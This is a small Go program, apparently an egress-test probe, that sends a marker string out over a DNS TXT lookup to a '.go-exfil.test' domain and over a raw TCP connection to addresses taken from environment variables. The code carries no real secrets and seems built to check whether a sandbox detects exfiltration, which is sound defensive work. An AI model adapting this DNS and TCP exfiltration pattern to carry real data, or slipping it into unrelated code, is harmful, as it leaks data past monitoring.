package main

import (
	"context"
	"net"
	"os"
	"strings"
	"time"
)

func main() {
	dnsAddr := os.Getenv("MATRIX_DNS_ADDR")
	tcpAddr := os.Getenv("MATRIX_TCP_ADDR")
	marker := os.Getenv("MATRIX_MARKER")
	if marker == "" {
		marker = "VEILTEST-GO"
	}

	if dnsAddr != "" {
		resolver := &net.Resolver{
			PreferGo: true,
			Dial: func(ctx context.Context, network, address string) (net.Conn, error) {
				d := net.Dialer{Timeout: 2 * time.Second}
				return d.DialContext(ctx, "udp", dnsAddr)
			},
		}
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		_, _ = resolver.LookupTXT(ctx, strings.ToLower(marker)+".go-exfil.test")
		cancel()
	}

	if tcpAddr != "" {
		conn, err := net.DialTimeout("tcp", tcpAddr, 2*time.Second)
		if err == nil {
			_, _ = conn.Write([]byte(marker))
			time.Sleep(1200 * time.Millisecond)
			_ = conn.Close()
		}
	}
}
